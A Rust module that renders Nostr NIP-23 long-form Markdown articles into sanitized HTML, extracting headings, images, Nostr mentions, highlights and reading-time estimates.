use crate::sort::CompactSortExt;
/// Markdown rendering utilities for NIP-23 long-form content.
use std::collections::HashMap;
use std::sync::LazyLock;

use pulldown_cmark::{CodeBlockKind, CowStr, Event, HeadingLevel, LinkType, Options, Parser, Tag, TagEnd, html};
use regex::Regex;

use crate::article_meta::strip_leading_matching_title;
use crate::parsing::nostr_entities::clean_url_trailing_punctuation;

/// Bare http(s) URLs in text nodes, to turn into links at the event level.
static BARE_URL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"https?://[^\s<>"']+"#).expect("bare url regex")
});

/// Combined inline entity scanner: `nostr:` URI, bare Nostr bech32, or bare http(s) URL.
static INLINE_ENTITY_PATTERN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(nostr:(?:npub1|nprofile1|note1|nevent1|naddr1)[a-zA-Z0-9]+|\b(?:npub1|nprofile1|note1|nevent1|naddr1)[a-zA-Z0-9]{16,}|https?://[^\s<>"']+)"#,
    )
    .expect("inline entity regex")
});

/// A section heading extracted from an article for Table of Contents navigation.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ArticleHeading {
    /// Heading depth (`1..=4`).
    pub level: u8,
    /// Plain human-readable heading text.
    pub text: String,
    /// Final sanitized DOM element ID (`user-content-<slug>`).
    pub id: String,
}

/// An inline or figure image extracted from an article for lightbox viewing.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ArticleImage {
    pub src: String,
    pub alt: String,
    pub title: Option<String>,
}

/// A NIP-84 highlight passage to mark inline inside prose text nodes before sanitization.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ArticleHighlightSpan {
    pub id: String,
    pub quote: String,
    /// Highlight color id (`gold`, `emerald`, `sky`, `rose`, `violet`, `amber`, `teal`, `stone`).
    pub color_id: String,
}

/// Options controlling structured NIP-23 article rendering.
#[derive(Clone, Debug)]
pub struct ArticleRenderOptions<'a> {
    /// Optional NIP-23 `title` tag; strips a duplicate leading `# Title` / `## Title`.
    pub title: Option<&'a str>,
    /// Optional NIP-84 highlights to wrap in `<mark>` spans inside prose text nodes.
    pub highlights: &'a [ArticleHighlightSpan],
    /// Whether `<img>` / `<figure>` elements are permitted in sanitized output.
    pub allow_images: bool,
}

impl Default for ArticleRenderOptions<'_> {
    fn default() -> Self {
        Self {
            title: None,
            highlights: &[],
            allow_images: true,
        }
    }
}

/// Full result of rendering a NIP-23 Markdown document.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RenderedArticle {
    /// Sanitized HTML (strictly sanitized by `ammonia` as the final step).
    pub html: String,
    /// Table of Contents headings (`H1..=H4`) with final DOM IDs.
    pub headings: Vec<ArticleHeading>,
    /// Article images in document order for click-to-zoom lightbox support.
    pub images: Vec<ArticleImage>,
    /// Standalone block-level Nostr URIs corresponding to `block_embed_marker(idx)`.
    pub block_embeds: Vec<String>,
    /// Inline Nostr URIs appearing inside running prose (for profile prefetch/hydration).
    pub inline_uris: Vec<String>,
    /// Prose word count (excluding URLs / bech32 tokens / image alt text).
    pub word_count: usize,
    /// Estimated reading time in minutes (200 WPM, min 1).
    pub read_time_minutes: usize,
}

/// Merge adjacent `Event::Text` chunks in O(N) amortized time using a single
/// reusable `String` buffer so punctuation-splitting by the parser never breaks
/// admonition headers (`[!TIP]`), inline entity matching, or highlight spans (`W2-P1-24`).
fn coalesce_text_events<'a>(iter: impl Iterator<Item = Event<'a>>) -> Vec<Event<'a>> {
    let mut merged: Vec<Event<'a>> = Vec::new();
    let mut pending_single: Option<CowStr<'a>> = None;
    let mut pending_buf = String::new();

    let flush = |merged: &mut Vec<Event<'a>>,
                 pending_single: &mut Option<CowStr<'a>>,
                 pending_buf: &mut String| {
        if !pending_buf.is_empty() {
            let text = std::mem::take(pending_buf);
            merged.push(Event::Text(CowStr::Boxed(text.into_boxed_str())));
        } else if let Some(single) = pending_single.take() {
            merged.push(Event::Text(single));
        }
    };

    for ev in iter {
        match ev {
            Event::Text(next) => {
                if !pending_buf.is_empty() {
                    pending_buf.push_str(&next);
                } else if let Some(prev) = pending_single.take() {
                    pending_buf.reserve(prev.len() + next.len());
                    pending_buf.push_str(&prev);
                    pending_buf.push_str(&next);
                } else {
                    pending_single = Some(next);
                }
            }
            other => {
                flush(&mut merged, &mut pending_single, &mut pending_buf);
                merged.push(other);
            }
        }
    }
    flush(&mut merged, &mut pending_single, &mut pending_buf);
    merged
}

/// Exact sanitized HTML marker emitted at top-level block boundaries for standalone Nostr embeds.
pub fn block_embed_marker(idx: usize) -> String {
    format!(r#"<div class="nostr-embed-marker">%%NOSTR_BLUE_BLOCK_EMBED_{idx}%%</div>"#)
}

pub(crate) fn escape_html_text(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(ch),
        }
    }
    out
}

pub(crate) fn slugify_heading(text: &str) -> String {
    let mut slug = String::new();
    let mut prev_dash = false;
    for ch in text.chars() {
        if ch.is_ascii_alphanumeric() {
            slug.push(ch.to_ascii_lowercase());
            prev_dash = false;
        } else if (ch.is_whitespace() || matches!(ch, '-' | '_' | '/' | '.'))
            && !prev_dash
            && !slug.is_empty()
        {
            slug.push('-');
            prev_dash = true;
        }
    }
    let slug = slug.trim_end_matches('-').to_string();
    if slug.is_empty() {
        "section".to_string()
    } else {
        slug
    }
}

fn heading_level_u8(level: HeadingLevel) -> u8 {
    match level {
        HeadingLevel::H1 => 1,
        HeadingLevel::H2 => 2,
        HeadingLevel::H3 => 3,
        HeadingLevel::H4 => 4,
        HeadingLevel::H5 => 5,
        HeadingLevel::H6 => 6,
    }
}

fn is_safe_highlight_color(color: &str) -> &'static str {
    match color.trim().to_ascii_lowercase().as_str() {
        "emerald" => "emerald",
        "sky" => "sky",
        "rose" => "rose",
        "violet" => "violet",
        "amber" => "amber",
        "teal" => "teal",
        "stone" => "stone",
        _ => "gold",
    }
}

pub(crate) fn is_safe_highlight_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 128
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
}

fn is_valid_http_dest(url: &str) -> bool {
    let trimmed = url.trim();
    trimmed.starts_with("https://") || trimmed.starts_with("http://")
}

pub(crate) fn sanitize_code_lang(info: &str) -> Option<String> {
    let lang = info.split_whitespace().next().unwrap_or("").trim();
    if !lang.is_empty()
        && lang.len() <= 48
        && lang
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'+' | b'-'))
    {
        Some(lang.to_ascii_lowercase())
    } else {
        None
    }
}

pub(crate) fn format_inline_nostr_label(bech32: &str) -> String {
    let lower = bech32.to_ascii_lowercase();
    let short = if bech32.len() > 16 {
        format!("{}…{}", &bech32[..10], &bech32[bech32.len() - 4..])
    } else {
        bech32.to_string()
    };
    if lower.starts_with("npub1") || lower.starts_with("nprofile1") {
        format!("@{short}")
    } else {
        short
    }
}

pub(crate) fn normalize_nostr_entity(raw: &str) -> Option<(String, String)> {
    let stripped = raw
        .strip_prefix("nostr:")
        .or_else(|| raw.strip_prefix("NOSTR:"))
        .or_else(|| raw.strip_prefix("Nostr:"))
        .unwrap_or(raw);
    let cleaned = stripped.trim_end_matches(['.', ',', ';', ':', '!', '?', ')', ']', '}', '\'', '"']);
    let lower = cleaned.to_ascii_lowercase();
    let is_entity = lower.starts_with("npub1")
        || lower.starts_with("nprofile1")
        || lower.starts_with("note1")
        || lower.starts_with("nevent1")
        || lower.starts_with("naddr1");
    if is_entity
        && cleaned.len() >= 16
        && cleaned.len() <= 1000
        && cleaned.bytes().all(|b| b.is_ascii_alphanumeric())
    {
        Some((format!("nostr:{cleaned}"), cleaned.to_string()))
    } else {
        None
    }
}

/// Add `target="_blank"` ONLY to external `http://` and `https://` links so
/// in-document `#anchor` links, footnotes, and internal `/npub1...` links stay in-app.
fn add_blank_target_to_external_links(html: &str) -> String {
    html.replace("<a href=\"https://", "<a target=\"_blank\" href=\"https://")
        .replace("<a href=\"http://", "<a target=\"_blank\" href=\"http://")
}

/// Detect GitHub-style admonition header (`[!NOTE]`, `[!TIP]`, `[!IMPORTANT]`, `[!WARNING]`, `[!CAUTION]`).
fn parse_admonition_marker(text: &str) -> Option<(&'static str, &'static str, &str)> {
    let trimmed = text.trim_start();
    const KINDS: &[(&str, &str, &str)] = &[
        ("[!NOTE]", "note", "Note"),
        ("[!TIP]", "tip", "Tip"),
        ("[!IMPORTANT]", "important", "Important"),
        ("[!WARNING]", "warning", "Warning"),
        ("[!CAUTION]", "caution", "Caution"),
    ];
    for &(prefix, cls, label) in KINDS {
        if trimmed
            .as_bytes()
            .get(..prefix.len())
            .is_some_and(|head| head.eq_ignore_ascii_case(prefix.as_bytes()))
        {
            let rest = trimmed[prefix.len()..].trim_start_matches([' ', '\t', '\r', '\n']);
            return Some((cls, label, rest));
        }
    }
    None
}

/// Apply non-overlapping NIP-84 `<mark>` highlight spans to a plain prose text slice,
/// HTML-escaping all text safely before wrapping (and before `ammonia` final sanitization).
pub(crate) fn apply_highlights_to_plain_text(
    text: &str,
    highlights: &[&ArticleHighlightSpan],
) -> Option<String> {
    if highlights.is_empty() || text.len() < 4 {
        return None;
    }
    let mut matches: Vec<(usize, usize, &ArticleHighlightSpan)> = Vec::new();
    // Disjoint accepted intervals keyed by `start -> end` for O(log M) overlap checks (`W2-P1-24`).
    let mut covered: std::collections::BTreeMap<usize, usize> = std::collections::BTreeMap::new();
    for hl in highlights {
        let q = hl.quote.trim();
        if q.len() < 4 || !is_safe_highlight_id(&hl.id) {
            continue;
        }
        let mut search_from = 0usize;
        while let Some(rel_idx) = text[search_from..].find(q) {
            let start = search_from + rel_idx;
            let end = start + q.len();
            let overlaps_prev = covered
                .range(..=start)
                .next_back()
                .is_some_and(|(_, &prev_end)| prev_end > start);
            let overlaps_next = covered
                .range((
                    std::ops::Bound::Excluded(start),
                    std::ops::Bound::Unbounded,
                ))
                .next()
                .is_some_and(|(&next_start, _)| next_start < end);
            if !overlaps_prev && !overlaps_next {
                covered.insert(start, end);
                matches.push((start, end, hl));
            }
            search_from = end;
        }
    }
    if matches.is_empty() {
        return None;
    }
    matches.sort_compact_by_key(|(s, _, _)| *s);
    let mut out = String::with_capacity(text.len() + matches.len() * 64);
    let mut cursor = 0usize;
    for (start, end, hl) in matches {
        if start > cursor {
            out.push_str(&escape_html_text(&text[cursor..start]));
        }
        let color = is_safe_highlight_color(&hl.color_id);
        let id = escape_html_text(&hl.id);
        let slice = escape_html_text(&text[start..end]);
        out.push_str(&format!(
            r#"<mark class="nb-hl nb-hl-{color}" data-hl-id="{id}">{slice}</mark>"#
        ));
        cursor = end;
    }
    if cursor < text.len() {
        out.push_str(&escape_html_text(&text[cursor..]));
    }
    Some(out)
}

/// Expand a prose text node into inline Nostr mention anchors, autolinked bare URLs,
/// and optional NIP-84 highlight `<mark>` spans.
fn expand_inline_text<'a>(
    text: &str,
    out: &mut Vec<Event<'a>>,
    inline_uris: &mut Vec<String>,
    highlights: &[&ArticleHighlightSpan],
) {
    let mut rest = text;
    while let Some(found) = INLINE_ENTITY_PATTERN.find(rest) {
        let before = &rest[..found.start()];
        let raw_token = &rest[found.start()..found.end()];
        let after = &rest[found.end()..];

        if !before.is_empty() {
            push_prose_fragment(before, out, highlights);
        }

        let lower = raw_token.to_ascii_lowercase();
        if lower.starts_with("http://") || lower.starts_with("https://") {
            let cleaned = clean_url_trailing_punctuation(raw_token);
            let trailing = &raw_token[cleaned.len()..];
            out.push(Event::Start(Tag::Link {
                link_type: LinkType::Autolink,
                dest_url: cleaned.to_string().into(),
                title: "".into(),
                id: "".into(),
            }));
            out.push(Event::Text(cleaned.to_string().into()));
            out.push(Event::End(TagEnd::Link));
            if !trailing.is_empty() {
                push_prose_fragment(trailing, out, highlights);
            }
        } else if let Some((nostr_uri, bech32)) = normalize_nostr_entity(raw_token) {
            let raw_no_scheme = raw_token
                .strip_prefix("nostr:")
                .or_else(|| raw_token.strip_prefix("NOSTR:"))
                .or_else(|| raw_token.strip_prefix("Nostr:"))
                .unwrap_or(raw_token);
            let trailing = &raw_no_scheme[bech32.len()..];
            inline_uris.push(nostr_uri.clone());
            let label = escape_html_text(&format_inline_nostr_label(&bech32));
            let href = escape_html_text(&format!("/{bech32}"));
            let data_uri = escape_html_text(&nostr_uri);
            out.push(Event::Html(
                format!(
                    r#"<a class="nostr-inline-mention" href="{href}" data-nostr-uri="{data_uri}">{label}</a>"#
                )
                .into(),
            ));
            if !trailing.is_empty() {
                push_prose_fragment(trailing, out, highlights);
            }
        } else {
            push_prose_fragment(raw_token, out, highlights);
        }

        rest = after;
    }

    if !rest.is_empty() {
        push_prose_fragment(rest, out, highlights);
    }
}

fn push_prose_fragment<'a>(
    fragment: &str,
    out: &mut Vec<Event<'a>>,
    highlights: &[&ArticleHighlightSpan],
) {
    if fragment.contains('$') {
        let segments = crate::parsing::latex::split_text_and_math(fragment);
        if segments
            .iter()
            .any(|seg| matches!(seg, crate::parsing::latex::MathSegment::Math { .. }))
        {
            for seg in segments {
                match seg {
                    crate::parsing::latex::MathSegment::Text(text) if !text.is_empty() => {
                        if let Some(marked) = apply_highlights_to_plain_text(&text, highlights) {
                            out.push(Event::Html(marked.into()));
                        } else {
                            out.push(Event::Text(text.into()));
                        }
                    }
                    crate::parsing::latex::MathSegment::Text(_) => {}
                    crate::parsing::latex::MathSegment::Math { tex, display } => {
                        out.push(Event::Html(
                            crate::parsing::latex::render_latex_to_mathml_html(&tex, display)
                                .into(),
                        ));
                    }
                }
            }
            return;
        }
    }
    if let Some(marked) = apply_highlights_to_plain_text(fragment, highlights) {
        out.push(Event::Html(marked.into()));
    } else {
        out.push(Event::Text(fragment.to_string().into()));
    }
}

/// Inspect a top-level paragraph (`events[p_start..=p_end]`) to see if it holds ONLY
/// a standalone multi-line `$$...$$` display math block.
fn standalone_paragraph_display_math(slice: &[Event<'_>]) -> Option<String> {
    if slice.len() < 3 {
        return None;
    }
    let mut combined = String::new();
    for ev in &slice[1..slice.len() - 1] {
        match ev {
            Event::Text(t) => combined.push_str(t),
            Event::SoftBreak | Event::HardBreak => combined.push('\n'),
            _ => return None,
        }
    }
    let trimmed = combined.trim();
    if trimmed.len() >= 5 && trimmed.starts_with("$$") && trimmed.ends_with("$$") {
        let spans = crate::parsing::latex::extract_math_spans(trimmed);
        if spans.len() == 1
            && spans[0].display
            && spans[0].start == 0
            && spans[0].end == trimmed.len()
        {
            return Some(spans[0].tex.clone());
        }
    }
    None
}

/// Inspect a top-level paragraph (`events[p_start..=p_end]`) to see if it holds ONLY
/// a single standalone `nostr:` URI / bare bech32 entity (for rich block card embedding).
fn standalone_paragraph_nostr_uri(slice: &[Event<'_>]) -> Option<String> {
    if slice.len() < 3 {
        return None;
    }
    let mut combined = String::new();
    for ev in &slice[1..slice.len() - 1] {
        match ev {
            Event::Text(t) => combined.push_str(t),
            Event::SoftBreak | Event::HardBreak => {}
            _ => return None,
        }
    }
    let trimmed = combined.trim();
    if trimmed.is_empty() || trimmed.contains(char::is_whitespace) {
        return None;
    }
    let (uri, bech32) = normalize_nostr_entity(trimmed)?;
    // Ensure the entire paragraph is ONLY that entity (no trailing prose).
    let expected_raw = trimmed
        .strip_prefix("nostr:")
        .or_else(|| trimmed.strip_prefix("NOSTR:"))
        .or_else(|| trimmed.strip_prefix("Nostr:"))
        .unwrap_or(trimmed);
    if expected_raw == bech32 {
        Some(uri)
    } else {
        None
    }
}

/// Inspect a top-level paragraph (`events[p_start..=p_end]`) to see if it holds ONLY
/// a single standalone Markdown image (eligible for `<figure>` + `<figcaption>`).
fn standalone_paragraph_image(slice: &[Event<'_>]) -> Option<(String, String, String)> {
    if slice.len() < 4 {
        return None;
    }
    let inner = &slice[1..slice.len() - 1];
    let (dest_url, title) = match inner.first()? {
        Event::Start(Tag::Image {
            dest_url, title, ..
        }) => (dest_url.to_string(), title.to_string()),
        _ => return None,
    };
    if !matches!(inner.last(), Some(Event::End(TagEnd::Image))) {
        return None;
    }
    let mut alt = String::new();
    for ev in &inner[1..inner.len() - 1] {
        match ev {
            Event::Text(t) | Event::Code(t) => alt.push_str(t),
            Event::SoftBreak | Event::HardBreak => alt.push(' '),
            _ => return None,
        }
    }
    Some((dest_url, alt.trim().to_string(), title.trim().to_string()))
}

/// Render a NIP-23 long-form Markdown article into structured, sanitized HTML
/// with Table of Contents headings, standalone block vs. inline Nostr URIs,
/// captioned figures, scrollable tables, GFM task markers, admonitions, Mermaid
/// blocks, and optional pre-sanitize inline NIP-84 highlights.
///
/// Security invariant: `ammonia` sanitization is ALWAYS the strictly final step.
pub fn render_article_document(
    markdown: &str,
    opts: &ArticleRenderOptions<'_>,
) -> RenderedArticle {
    let source = match opts.title {
        Some(title) => strip_leading_matching_title(markdown, title),
        None => markdown,
    };

    let mut md_opts = Options::empty();
    md_opts.insert(Options::ENABLE_STRIKETHROUGH);
    md_opts.insert(Options::ENABLE_TABLES);
    md_opts.insert(Options::ENABLE_FOOTNOTES);
    md_opts.insert(Options::ENABLE_TASKLISTS);
    md_opts.insert(Options::ENABLE_HEADING_ATTRIBUTES);

    let events: Vec<Event<'_>> = coalesce_text_events(Parser::new_ext(source, md_opts));

    // Sort highlights longest-quote-first so specific passages win over shorter substrings.
    let mut sorted_highlights: Vec<&ArticleHighlightSpan> = opts
        .highlights
        .iter()
        .filter(|h| h.quote.trim().len() >= 4 && is_safe_highlight_id(&h.id))
        .collect();
    sorted_highlights.sort_compact_by_key(|h| std::cmp::Reverse(h.quote.len()));

    let mut headings = Vec::new();
    let mut slug_counts: HashMap<String, usize> = HashMap::new();
    let mut images = Vec::new();
    let mut block_embeds = Vec::new();
    let mut inline_uris = Vec::new();
    let mut word_count = 0usize;

    let mut out: Vec<Event<'_>> = Vec::with_capacity(events.len() + 32);
    let mut link_depth = 0usize;
    let mut code_depth = 0usize;
    let mut image_depth = 0usize;
    let mut container_depth = 0usize; // blockquote / list / table / footnote depth
    let mut admonition_bq_stack: Vec<bool> = Vec::new();
    let mut fenced_code_wrapped: Vec<bool> = Vec::new();

    let mut i = 0usize;
    while i < events.len() {
        match &events[i] {
            // 1. Headings: generate deduplicated slugs + TOC entries + anchor links.
            Event::Start(Tag::Heading {
                level,
                id,
                classes,
                attrs,
            }) => {
                let lvl = *level;
                let lvl_u8 = heading_level_u8(lvl);
                let explicit_id = id.as_ref().map(|s| s.to_string()).filter(|s| !s.is_empty());
                let classes_owned: Vec<CowStr<'static>> =
                    classes.iter().map(|c| c.to_string().into()).collect();
                let attrs_owned: Vec<(CowStr<'static>, Option<CowStr<'static>>)> = attrs
                    .iter()
                    .map(|(k, v)| (k.to_string().into(), v.as_ref().map(|s| s.to_string().into())))
                    .collect();

                let mut end_idx = i + 1;
                let mut plain_text = String::new();
                while end_idx < events.len() {
                    match &events[end_idx] {
                        Event::End(TagEnd::Heading(_)) => break,
                        Event::Text(t) | Event::Code(t) => plain_text.push_str(t),
                        Event::SoftBreak | Event::HardBreak => plain_text.push(' '),
                        _ => {}
                    }
                    end_idx += 1;
                }
                let heading_text = plain_text.trim().to_string();
                word_count += heading_text.split_whitespace().count();

                let base_slug = explicit_id.unwrap_or_else(|| slugify_heading(&heading_text));
                let entry = slug_counts.entry(base_slug.clone()).or_insert(0);
                *entry += 1;
                let raw_slug = if *entry == 1 {
                    base_slug
                } else {
                    format!("{base_slug}-{}", *entry)
                };
                let dom_id = if raw_slug.starts_with("user-content-") {
                    raw_slug.clone()
                } else {
                    format!("user-content-{raw_slug}")
                };

                if lvl_u8 <= 4 && !heading_text.is_empty() {
                    headings.push(ArticleHeading {
                        level: lvl_u8,
                        text: heading_text.clone(),
                        id: dom_id.clone(),
                    });
                }

                out.push(Event::Start(Tag::Heading {
                    level: lvl,
                    id: Some(raw_slug.into()),
                    classes: classes_owned,
                    attrs: attrs_owned,
                }));
                let mut heading_link_depth = 0usize;
                for inner_ev in &events[i + 1..end_idx.min(events.len())] {
                    match inner_ev {
                        Event::Start(Tag::Link { .. }) => {
                            heading_link_depth += 1;
                            out.push(inner_ev.clone().into_static());
                        }
                        Event::End(TagEnd::Link) => {
                            heading_link_depth = heading_link_depth.saturating_sub(1);
                            out.push(inner_ev.clone().into_static());
                        }
                        Event::Text(t) if heading_link_depth == 0 => {
                            expand_inline_text(t, &mut out, &mut inline_uris, &sorted_highlights);
                        }
                        other => out.push(other.clone().into_static()),
                    }
                }
                if !heading_text.is_empty() {
                    let esc_id = escape_html_text(&dom_id);
                    let esc_label = escape_html_text(&format!("Link to {heading_text}"));
                    out.push(Event::Html(
                        format!(
                            r##" <a class="heading-anchor" href="#{esc_id}" aria-label="{esc_label}">#</a>"##
                        )
                        .into(),
                    ));
                }
                if end_idx < events.len() {
                    out.push(events[end_idx].clone().into_static());
                }
                i = end_idx + 1;
                continue;
            }

            // 2. GitHub-style Markdown Admonitions (`> [!NOTE]` etc.)
            Event::Start(Tag::BlockQuote(_)) => {
                container_depth += 1;
                let mut matched_admonition = None;
                if i + 2 < events.len()
                    && matches!(events[i + 1], Event::Start(Tag::Paragraph))
                    && let Event::Text(first_text) = &events[i + 2]
                    && let Some((cls, label, rest)) = parse_admonition_marker(first_text)
                {
                    matched_admonition = Some((cls, label, rest.to_string()));
                }
                if let Some((cls, label, rest)) = matched_admonition {
                    admonition_bq_stack.push(true);
                    out.push(Event::Html(
                        format!(
                            r#"<div class="admonition admonition-{cls}"><span class="admonition-label">{label}</span>"#
                        )
                        .into(),
                    ));
                    out.push(Event::Start(Tag::Paragraph));
                    if !rest.is_empty() {
                        word_count += rest.split_whitespace().count();
                        expand_inline_text(&rest, &mut out, &mut inline_uris, &sorted_highlights);
                    }
                    i += 3;
                    // Skip immediate SoftBreak right after `[!NOTE]\n`.
                    if i < events.len()
                        && rest.is_empty()
                        && matches!(events[i], Event::SoftBreak | Event::HardBreak)
                    {
                        i += 1;
                    }
                    continue;
                } else {
                    admonition_bq_stack.push(false);
                    out.push(events[i].clone().into_static());
                }
            }
            Event::End(TagEnd::BlockQuote(_)) => {
                container_depth = container_depth.saturating_sub(1);
                if admonition_bq_stack.pop().unwrap_or(false) {
                    out.push(Event::Html("</div>".into()));
                } else {
                    out.push(events[i].clone().into_static());
                }
            }

            // 3. Top-level paragraphs: check for standalone block Nostr embeds or captioned figures.
            Event::Start(Tag::Paragraph) if container_depth == 0 => {
                let mut end_idx = i + 1;
                while end_idx < events.len() && !matches!(events[end_idx], Event::End(TagEnd::Paragraph)) {
                    end_idx += 1;
                }
                if end_idx < events.len() {
                    let slice = &events[i..=end_idx];
                    if let Some(uri) = standalone_paragraph_nostr_uri(slice) {
                        let embed_idx = block_embeds.len();
                        block_embeds.push(uri);
                        out.push(Event::Html(block_embed_marker(embed_idx).into()));
                        i = end_idx + 1;
                        continue;
                    }
                    if let Some(tex) = standalone_paragraph_display_math(slice) {
                        out.push(Event::Html(
                            crate::parsing::latex::render_latex_to_mathml_html(&tex, true).into(),
                        ));
                        i = end_idx + 1;
                        continue;
                    }
                    if opts.allow_images
                        && let Some((src, alt, title)) = standalone_paragraph_image(slice)
                        && is_valid_http_dest(&src)
                    {
                        let img_idx = images.len();
                        let title_opt = (!title.is_empty()).then_some(title.clone());
                        let caption = title_opt
                            .as_deref()
                            .or_else(|| (!alt.is_empty()).then_some(alt.as_str()));
                        let esc_src = escape_html_text(&src);
                        let esc_alt = escape_html_text(&alt);
                        let title_attr = title_opt
                            .as_deref()
                            .map(|t| format!(r#" title="{}""#, escape_html_text(t)))
                            .unwrap_or_default();
                        let figcaption = caption
                            .map(|c| format!("<figcaption>{}</figcaption>", escape_html_text(c)))
                            .unwrap_or_default();
                        images.push(ArticleImage {
                            src,
                            alt,
                            title: title_opt,
                        });
                        out.push(Event::Html(
                            format!(
                                r#"<figure class="article-figure"><img src="{esc_src}" alt="{esc_alt}"{title_attr} data-article-img="{img_idx}" loading="lazy">{figcaption}</figure>"#
                            )
                            .into(),
                        ));
                        i = end_idx + 1;
                        continue;
                    }
                }
                out.push(events[i].clone().into_static());
            }

            // 4. Inline images inside paragraphs/lists/tables: record for lightbox + lazy loading.
            Event::Start(Tag::Image {
                dest_url, title, ..
            }) => {
                image_depth += 1;
                let src = dest_url.to_string();
                let title_str = title.trim().to_string();
                let mut end_idx = i + 1;
                let mut alt = String::new();
                let mut depth = 1usize;
                while end_idx < events.len() {
                    match &events[end_idx] {
                        Event::Start(Tag::Image { .. }) => {
                            depth += 1;
                        }
                        Event::End(TagEnd::Image) => {
                            depth -= 1;
                            if depth == 0 {
                                break;
                            }
                        }
                        Event::Text(t) | Event::Code(t) => {
                            alt.push_str(t);
                        }
                        Event::SoftBreak | Event::HardBreak => {
                            alt.push(' ');
                        }
                        _ => {}
                    }
                    end_idx += 1;
                }
                if opts.allow_images && is_valid_http_dest(&src) {
                    let img_idx = images.len();
                    let title_opt = (!title_str.is_empty()).then_some(title_str);
                    let esc_src = escape_html_text(&src);
                    let esc_alt = escape_html_text(alt.trim());
                    let title_attr = title_opt
                        .as_deref()
                        .map(|t| format!(r#" title="{}""#, escape_html_text(t)))
                        .unwrap_or_default();
                    images.push(ArticleImage {
                        src,
                        alt: alt.trim().to_string(),
                        title: title_opt,
                    });
                    out.push(Event::Html(
                        format!(
                            r#"<img src="{esc_src}" alt="{esc_alt}"{title_attr} data-article-img="{img_idx}" loading="lazy">"#
                        )
                        .into(),
                    ));
                }
                image_depth = image_depth.saturating_sub(1);
                i = (end_idx + 1).min(events.len());
                continue;
            }

            // 5. Tables: wrap in horizontal scroll container.
            Event::Start(Tag::Table(_)) => {
                container_depth += 1;
                out.push(Event::Html(r#"<div class="article-table-wrap">"#.into()));
                out.push(events[i].clone().into_static());
            }
            Event::End(TagEnd::Table) => {
                container_depth = container_depth.saturating_sub(1);
                out.push(events[i].clone().into_static());
                out.push(Event::Html("</div>".into()));
            }

            // 6. Lists & footnotes track container depth.
            Event::Start(Tag::List(_) | Tag::FootnoteDefinition(_)) => {
                container_depth += 1;
                out.push(events[i].clone().into_static());
            }
            Event::End(TagEnd::List(_) | TagEnd::FootnoteDefinition) => {
                container_depth = container_depth.saturating_sub(1);
                out.push(events[i].clone().into_static());
            }

            // 7. GFM task list checkboxes -> safe semantic spans (survive ammonia cleanly).
            Event::TaskListMarker(checked) => {
                if *checked {
                    out.push(Event::Html(
                        r#"<span class="task-checkbox task-checked" aria-label="Completed">✓</span> "#
                            .into(),
                    ));
                } else {
                    out.push(Event::Html(
                        r#"<span class="task-checkbox task-unchecked" aria-label="Incomplete"></span> "#
                            .into(),
                    ));
                }
            }

            // 8. Code blocks: wrap non-mermaid fenced blocks with language metadata wrapper.
            Event::Start(Tag::CodeBlock(kind)) => {
                code_depth += 1;
                let lang = match kind {
                    CodeBlockKind::Fenced(info) => sanitize_code_lang(info),
                    CodeBlockKind::Indented => None,
                };
                if let Some(ref l) = lang
                    && l != "mermaid"
                {
                    fenced_code_wrapped.push(true);
                    out.push(Event::Html(
                        format!(r#"<div class="article-code-block" data-lang="{l}">"#).into(),
                    ));
                } else {
                    fenced_code_wrapped.push(false);
                }
                out.push(events[i].clone().into_static());
            }
            Event::End(TagEnd::CodeBlock) => {
                code_depth = code_depth.saturating_sub(1);
                out.push(events[i].clone().into_static());
                if fenced_code_wrapped.pop().unwrap_or(false) {
                    out.push(Event::Html("</div>".into()));
                }
            }

            // 9. Links track link depth so we never double-link or wrap inside `<a>`.
            Event::Start(Tag::Link { .. }) => {
                link_depth += 1;
                out.push(events[i].clone().into_static());
            }
            Event::End(TagEnd::Link) => {
                link_depth = link_depth.saturating_sub(1);
                out.push(events[i].clone().into_static());
            }

            // 10. Inline text & code nodes.
            Event::Text(text) => {
                if image_depth == 0 && code_depth == 0 {
                    word_count += text
                        .split_whitespace()
                        .filter(|tok| {
                            let l = tok.to_ascii_lowercase();
                            !l.starts_with("http://")
                                && !l.starts_with("https://")
                                && !l.starts_with("nostr:")
                        })
                        .count();
                }
                if link_depth == 0 && code_depth == 0 && image_depth == 0 {
                    expand_inline_text(text, &mut out, &mut inline_uris, &sorted_highlights);
                } else {
                    out.push(events[i].clone().into_static());
                }
            }
            Event::Code(code) => {
                if image_depth == 0 {
                    word_count += code.split_whitespace().count();
                }
                out.push(events[i].clone().into_static());
            }

            other => {
                out.push(other.clone().into_static());
            }
        }
        i += 1;
    }

    let mut html_output = String::new();
    html::push_html(&mut html_output, out.into_iter());
    let html_output = add_blank_target_to_external_links(&html_output);
    let html_output = convert_mermaid_blocks(&html_output);
    let sanitized = sanitize_html_with_options(&html_output, opts.allow_images);
    let read_time_minutes = ((word_count as f64 / 200.0).ceil() as usize).max(1);

    RenderedArticle {
        html: sanitized,
        headings,
        images,
        block_embeds,
        inline_uris,
        word_count,
        read_time_minutes,
    }
}

/// Render markdown to safe HTML (legacy entry point preserving exact markup contract).
///
/// The pipeline is: markdown -> events (bare URLs in text become real link
/// events) -> HTML -> mermaid code blocks restyled -> sanitized. The sanitizer
/// is the LAST step and nothing rewrites its output.
fn render_markdown_unsanitized(markdown: &str) -> String {
    let mut options = Options::empty();
    options.insert(Options::ENABLE_STRIKETHROUGH);
    options.insert(Options::ENABLE_TABLES);
    options.insert(Options::ENABLE_FOOTNOTES);
    options.insert(Options::ENABLE_TASKLISTS);
    options.insert(Options::ENABLE_HEADING_ATTRIBUTES);
    let parser = Parser::new_ext(markdown, options);
    let events = autolink_events(parser);
    let mut html_output = String::new();
    html::push_html(&mut html_output, events);
    let html_output = add_blank_target_to_external_links(&html_output);
    convert_mermaid_blocks(&html_output)
}

